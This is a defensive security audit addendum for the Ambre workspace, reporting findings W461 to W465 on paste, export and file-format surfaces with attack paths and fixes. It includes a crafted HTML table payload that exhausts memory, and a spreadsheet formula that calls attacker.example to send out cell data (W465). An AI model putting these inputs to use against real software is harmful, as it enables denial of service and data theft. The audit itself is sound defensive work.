# AMBRE -- SECURITY AUDIT: THE WORKSPACE PRE-AUDIT OF THE INPUT SURFACES

> An addendum to [`security-preaudit-workspace-2026-11-30-consolidated.md`](security-preaudit-workspace-2026-11-30-consolidated.md),
> whose identifiers it continues from `W461`.

This addendum holds a third pass of the MVP Story "A security pre-audit of the workspace outside
the call path". Its scope is the section "Coverage left" of the consolidated report: the surfaces
that read foreign bytes or bytes a peer writes. It is an audit alone: it fixes nothing and ticks no
box.

Tree: `ccr-cd7c4606-wmq4hy` at `f95c5cb`, read on 2026-12-01. Nothing was built, run or modified.
Every finding comes from a read of the code, and none was executed. Where a step rests on code
this pass did not read, the entry says so. The author of this addendum read again the code of each
high and each medium finding.

The pass runs in seven steps, in the order of the brief. A finding that an earlier pass lists is
cited by its identifier in one line, and is not reported again.

## Summary

Counted on 2026-12-01, from the sections below.

| Step | High | Medium | Low | Info |
| :-- | :-- | :-- | :-- | :-- |
| 1. Prose | 0 | 2 | 0 | 1 |
| 2. Trame | 0 | 1 | 1 | 0 |

## Step 1: Prose

**Read:** `ambre-prose/src/logic/clipboard/html_paste.rs` (whole, a test module),
`table_paste.rs` (43 to 220); `ambre-convert/src/engine/prose/html_read.rs` (by search, then 780 to
1040 and 1120 to 1170), `html_write.rs` (261 to 510), `md_write.rs` (60 to 520), `md_read.rs` and
`html_doc.rs` (by search); `ambre-convert/src/engine/html.rs` (by search);
`ambre-prose/src/logic/interop.rs` (720 to 870, by search elsewhere), `docfile.rs` (whole),
`conversion.rs` (170 to 230), `tables.rs` (317 to 352); `ambre-app/src/host/pipe.rs` (255 to 290).

### W461 -- medium -- A pasted HTML table of empty rows mints 64 cells for each four bytes

- **Where:** `crates/ambre-app/src/host/pipe.rs:272-275` (the HTML half, with no size bound);
  `crates/ambre-prose/src/logic/conversion.rs:182-204` (a foreign paste goes to the converter);
  `crates/ambre-convert/src/engine/prose/html_read.rs:337-341` (`COLUMNS_MAX`, `ROWSPAN_MAX`),
  `:793-796` (each `tr` opens a row, cells or not), `:969-1036` (`layout`);
  `crates/ambre-prose/src/logic/clipboard/table_paste.rs:175-217` (`place_table`);
  `crates/ambre-prose/src/logic/tables.rs:317-352` (`mint_table`, one row per row, no cap).
- **Rule:** no row found that bounds the rows of a pasted table.
- **Path:**
  1. A page of another origin handles `copy` and sets `text/html` to
     `<table><tr><td colspan=64 rowspan=0>x` followed by N copies of `<tr>`.
  2. The user pastes into a Prose document. The listener reads the HTML whole.
  3. `layout` covers every row below the first cell, 64 slots wide, so each empty row becomes 64
     slots. The width cap holds, and the row count has no cap.
  4. `place_table` calls `mint_table` with N rows and 64 columns. Each row mints one tree node per
     column on the Logic thread, then the commit reaches every member.
- **Premise:** a browser hands the `text/html` of another page to the paste event. That is the
  normal behaviour of a copy and a paste, and it is not verified here.
- **Not read:** the cost of `mint_row` and of `write_region` per cell; the size of the delta that
  the sync layer sends for one commit.
- **Impact:** 1 MB of HTML asks for about 16 million cells. The Logic thread stalls or runs out of
  memory. If the commit lands, the document grows for every member, and each open pays the cost.
- **Fix:** cap the rows of a pasted table, and the cells of one paste, before `mint_table`. Cap the
  bytes of the HTML half at the host.

### W462 -- medium -- The export walk of Prose recurses once per nested list item or cell

- **Where:** `crates/ambre-prose/src/logic/interop.rs:788-801` (`walk_children`), `:803`
  (`walk_block`), `:830-834` (a list item walks its children), `:839-856` (a cell walks its
  blocks); `crates/ambre-convert/src/engine/prose/md_write.rs:72-77` (`Indent::under`),
  `:167-230` (`item`, recursive).
- **Rule:** `PROSE-140` (`INV`, `verified`): "A walk of the block tree MUST hold a bounded depth of
  the call stack, whatever depth a peer gave the tree." Its tests hold the layout, the word count
  and the cell lookup. No test holds the export walk.
- **Path:**
  1. Mallory, a writer, sends signed deltas that nest D list items, each the child of the one
     before. A table nested in a cell D times takes the same path.
  2. An honest member exports the document to Markdown, HTML, Word or ODT.
  3. `walk_roots` takes one top-level block. `walk_block` and `walk_children` call each other once
     per level, on the Logic thread.
  4. For Markdown, `item` recurses again per level, and each level copies an indent one marker
     longer. The indents cost D squared bytes.
- **Not read:** the stack size of the Logic worker in the browser; the writers of Word and ODT,
  which take the same form.
- **Impact:** at a depth of some tens of thousands, the stack of the Logic worker overflows and
  the worker traps. The export of that document fails for every member, and the trap ends the work
  that the worker held.
- **Fix:** walk the tree with an explicit stack, as the layout does, or refuse past a nesting
  depth and report the loss. Add the export walk to the tests of `PROSE-140`.

### W463 -- info -- A plaintext `.ambre` file carries the whole history of the document

- **Where:** `crates/ambre-prose/src/logic/docfile.rs:14-27` (`ExportMode::Snapshot`);
  `specs/1-Foundations/ambre-spec-docfile.md:102`.
- **Fact:** the plaintext file holds the Loro snapshot, with its history. A user who mails the
  file also sends every text that a member deleted, and the PeerID of each change. The threat table
  of the spec says "every value of the document". A reader takes that for the current values.
- **Fix:** state in the spec and in the save dialog that the file holds the history. Offer a
  shallow snapshot for a file that leaves the device.

### Checked and found sound

- **HTML export:** each text and attribute value is escaped and each control character dropped
  (`html_write.rs:488-502`). A link is written only when its scheme opens (`:333-337`). A picture is a
  `data:` address of a type the writer names (`:271-277`).
- **Markdown export:** each syntax character of a text is escaped (`md_write.rs:454-466`), a line
  that opens a block is escaped (`:470-479`), and a link target cannot end its destination
  (`:437-450`). A link that could run code is written as its text (`:358-364`).
- **HTML paste:** the tree has a nesting cap of 128 (`engine/html.rs:42`). A `script`, a `style`, a
  handler and a hidden element leave only their text. A pasted link passes the scheme list
  (`html_read.rs:1126-1131`).
- **Imported links:** a Markdown or HTML import stores any target, and the click and the print
  check the scheme before they open it (`ambre-prose/src/input.rs:487`, `logic/print.rs:231`).
- **Markdown import:** list nesting is capped at 16 (`md_read.rs:34`); raw HTML and pictures are
  dropped and reported.
- **Native file:** `docfile.rs` reads the header through `read_ambre_plaintext_as` and imports
  through the snapshot path of the schema.

## Step 2: Trame

**Read:** `ambre-trame/src/logic/clipboard.rs` (25 to 199), `interop.rs` (307 to 330, 445 to
585), `xlsx.rs` (33 to 90, 985 to 1068), `print.rs` (150 to 195, 400 to 470), `cells.rs` (20 to 95,
205 to 230); `model/axis.rs` (226 to 420), `model/sheet_index.rs` (by search), `model/line.rs`
(whole); `ambre-core/src/index.rs` (551 to 600).

Trame has no paste of HTML. A paste reads the private payload (`W412`) or the plain text (`W414`).
The CSV export that a desktop spreadsheet runs is `W439`.

### W464 -- medium -- One far cell sizes the dense grid of a CSV export and the pages of a PDF export

- **Where:** `crates/ambre-trame/src/logic/interop.rs:527-548` (`used_extent`), `:466-526`
  (`csv_write_request`, one string per cell of the rectangle); `crates/ambre-trame/src/logic/print.rs:411-422`
  (`print_extent`, which also takes each style and merge key), `:150-191` (`paginate`);
  `crates/ambre-trame/src/model/axis.rs:321-380` (`build`, no cap on the count of lines).
- **Rule:** no row found that bounds the cells of an export.
- **Path:**
  1. Mallory, a writer, appends R row elements and C column elements to the line lists of a sheet.
     The bytes grow as R plus C. Mallory writes one value, or one style, at the last row and the
     last column.
  2. An honest member exports the sheet to CSV. `used_extent` answers that corner, and
     `csv_write_request` builds R times C strings in one call on the Logic thread, then formats
     each one.
  3. A PDF export of the same sheet cuts R times C cells into pages. The slices are paced, but the
     recorder keeps every page until the converter writes the file.
- **Not read:** whether a later stage of the index caps the lines at `TOTAL_ROWS` (100 000) and
  `TOTAL_COLS` (1 000); the size of an empty recorded page. With those caps, the CSV rectangle
  still holds 100 million strings.
- **Impact:** the Logic thread stalls or runs out of memory on an export of a sheet that shows one
  value.
- **Fix:** write a CSV row by row from the cells that hold a value, in slices. Cap the cells and
  the pages of one export, and report the cut.

### W465 -- low -- The XLSX export writes any Excel formula that a peer stores behind the verbatim marker

- **Where:** `crates/ambre-trame/src/logic/xlsx.rs:33` (`VERBATIM_MARKER` is `\0`), `:61-65`
  (`verbatim_formula`), `:998-1005` (the export writes it "byte for byte");
  `crates/ambre-trame/src/logic/cells.rs:39-45` (the cell shows the text without the marker).
- **Rule:** `TRAME-IO-011` keeps a formula that an import could not run. No row states who may
  write the marker.
- **Path:** Mallory writes a cell whose stored text is the marker, then
  `=WEBSERVICE("https://attacker.example/?"&A1)`. Trame shows that text as a value and runs
  nothing. An honest member exports the workbook to XLSX and opens the file in a desktop
  spreadsheet, which runs the formula once editing is enabled.
- **Not read:** the formula checks of `ambre-xlsx`, beyond its length cap
  (`crates/ambre-xlsx/src/formula.rs:43`).
- **Impact:** the desktop spreadsheet of the victim sends the cells of the sheet to an address of
  the attacker, behind the prompts of that program. `W439` is the CSV form of the same class.
- **Fix:** keep the verbatim marker only on cells that the import wrote, for example in a register
  that the import signs. Refuse, at the export, a function that reaches the network.

### Checked and found sound

- **Text paste:** each field becomes a cell; the count of cells grows with the bytes
  (`clipboard.rs:80-112`). `materialize` refuses a cell past 10 000 lines beyond the high-water mark
  (`cells.rs:205-215`). `Pos` plus `Len` saturates (`ambre-core/src/index.rs:551-557`).
- **CSV file name:** the sheet name is cleaned and bounded (`interop.rs:504-511`).
- **Hiding registers:** a register that does not parse is refused whole (`axis.rs:238-244`); a
  duplicate line identifier is shown once (`axis.rs:333-357`).
- **XLSX widths and heights:** a key that names no line is skipped (`xlsx.rs:1028-1066`).
